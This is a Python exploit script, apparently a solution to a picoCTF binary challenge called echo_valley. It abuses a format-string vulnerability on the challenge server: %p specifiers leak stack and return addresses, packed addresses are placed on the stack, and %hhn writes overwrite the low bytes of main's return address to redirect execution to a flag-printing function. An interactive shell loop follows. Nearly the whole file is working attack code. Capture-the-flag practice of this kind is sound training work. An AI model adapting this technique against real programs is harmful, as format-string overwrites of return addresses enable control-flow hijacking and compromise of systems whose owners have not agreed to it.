#!/usr/bin/env python3
import socket
import sys

if len(sys.argv) != 2:
    print("Usage: python3 script.py <port>")
    sys.exit(1)

HOST = 'shape-facility.picoctf.net'
PORT = int(sys.argv[1])

# Connect
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((HOST, PORT))
print("[+] Connected!\n")

# Get initial response
sock.settimeout(2)
print(sock.recv(4096).decode())

# Demonstrate format string vulnerability
# Send 8 A's (0x4141414141414141) followed by 8 %p format specifiers
# The %p will leak stack addresses - when we see 0x4141414141414141 in the output,
# we know which stack position our input is at, allowing us to exploit the vulnerability
sock.sendall(b'AAAAAAAA%p%p%p%p%p%p%p%p\n')
print(sock.recv(4096).decode())

# Leak the return address from main's stack frame
# From offline analysis, we know the 21st position contains the return address
# (instruction following echo_valley call in main). We use %21$p to get the return
# address into main and %20$p to get main's stack frame address.
sock.sendall(b'%21$p\n')
response = sock.recv(4096).decode()
print(response)
return_addr = response.strip().split()[-1]
print(f"\n[*] Return address into main (from echo_valley): {return_addr}")

sock.sendall(b'%20$p\n')
response = sock.recv(4096).decode()
print(response)
main_frame_addr = response.strip().split()[-1]
print(f"[*] Main function stack frame address: {main_frame_addr}")

# Convert leaked address to integer and create two addresses (addr-7 and addr-8)
# We'll send these as 16 bytes in little endian format to overwrite specific memory
addr = int(main_frame_addr, 16)
addr_minus_7 = addr - 7
addr_minus_8 = addr - 8

# Pack addresses in little endian (8 bytes each) and concatenate them
# Format as \xXX for each byte
addr7_bytes = ''.join(f'\\x{b:02x}' for b in addr_minus_7.to_bytes(8, 'little'))
addr8_bytes = ''.join(f'\\x{b:02x}' for b in addr_minus_8.to_bytes(8, 'little'))
print(f"[*] Address 1 (addr-7): {addr7_bytes}")
print(f"[*] Address 2 (addr-8): {addr8_bytes}")

payload = addr_minus_7.to_bytes(8, 'little') + addr_minus_8.to_bytes(8, 'little')
print(f"[*] Sending payload...")
sock.sendall(b'AAAAAAAAAAAAAAAAAAAAAAAA' + payload + b'\n')
resp = sock.recv(4096)
print('response length: ' + str(len(resp)) + '\npayload length: ' + str(len(payload)))
print(resp)
print(' '.join(f'{b:02x}' for b in resp))
sock.sendall(b'%6$p\n')
response = sock.recv(4096).decode()
print(response)
sock.sendall(b'%7$p\n')
response = sock.recv(4096).decode()
print(response)
sock.sendall(b'%8$p\n')
response = sock.recv(4096).decode()
print(response)
sock.sendall(b'%9$p\n')
response = sock.recv(4096).decode()
print(response)
sock.sendall(b'%10$p\n')
response = sock.recv(4096).decode()
print(response)
sock.sendall(b'%11$p\n')
response = sock.recv(4096).decode()
print(response)

# Use printf %n vulnerability to overwrite return address and call print_flag
# From offline analysis, we know only the last 2 bytes of return address differ
# We need to write 0x69 to byte at addr-2 and 0x22 to byte at addr-1
# This will make the last 4 hex digits: 2269 (little endian on stack)
# Strategy: Break into two separate writes to avoid math complexity

# First write: 0x69 (105 decimal) to position 7 (addr-8)
print(f"\n[*] First write: sending 0x69 (105) bytes to position 7...")
format_string_1 = b'%105c%10$hhn\n'
sock.sendall(format_string_1)
resp = sock.recv(4096)

# Second write: 0x22 (34 decimal) to position 6 (addr-7)  
print(f"\n[*] Second write: sending 0x22 (34) bytes to position 6...")
format_string_2 = b'%34c%9$hhn\n'
sock.sendall(format_string_2)
resp = sock.recv(4096)

# Verify the return address was modified
print(f"\n[*] Verifying the return address modification...")
sock.sendall(b'%21$p\n')
response = sock.recv(4096).decode()
print(len(response) )
modified_addr = response.strip().split()[-1]
print(f"[*] Modified return address: {modified_addr}")
print(f"[*] Original return address: {return_addr}")
print(f"[*] Last four hex digits should now be 2269")

# Interactive mode
print("\n[*] Interactive mode - type your commands:\n")
sock.settimeout(None)
while True:
    cmd = input() + '\n'
    sock.sendall(cmd.encode())
    print(sock.recv(4096).decode())
